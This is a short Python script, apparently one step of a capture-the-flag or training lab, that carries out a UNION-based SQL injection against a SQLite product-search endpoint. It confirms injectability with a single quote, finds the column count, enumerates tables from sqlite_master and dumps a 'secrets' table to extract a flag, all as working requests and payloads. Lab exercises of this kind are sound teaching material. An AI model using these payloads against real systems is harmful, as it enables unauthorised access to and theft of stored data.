"""08 SQL injection (UNION-based) against a SQLite search endpoint."""
import requests
from common import BASE, step, show, find_flag, done

URL = f"{BASE}/sqli/products"


def q(payload):
    r = requests.get(URL, params={"q": payload})
    return r.status_code, r.json()


step("Baseline: normal search")
show("q=wid", q("wid"))

step("Single quote breaks the query -> injectable, and the error leaks the SQL")
show("q='", q("'"))

step("Find column count: UNION SELECT with 1,2,3... until no error")
for n in range(1, 6):
    cols = ",".join(["NULL"] * n)
    code, body = q(f"zzz' UNION SELECT {cols}-- -")
    print(f"    {n} column(s) -> {code}")
    if code == 200:
        break

step("Enumerate tables (SQLite keeps them in sqlite_master)")
code, body = q("zzz' UNION SELECT 1,name,sql FROM sqlite_master WHERE type='table'-- -")
for row in body["results"]:
    show("table", row)

step("Dump the secrets table")
code, body = q("zzz' UNION SELECT id,flag,NULL FROM secrets-- -")
show("rows", body)
done(find_flag(str(body)))
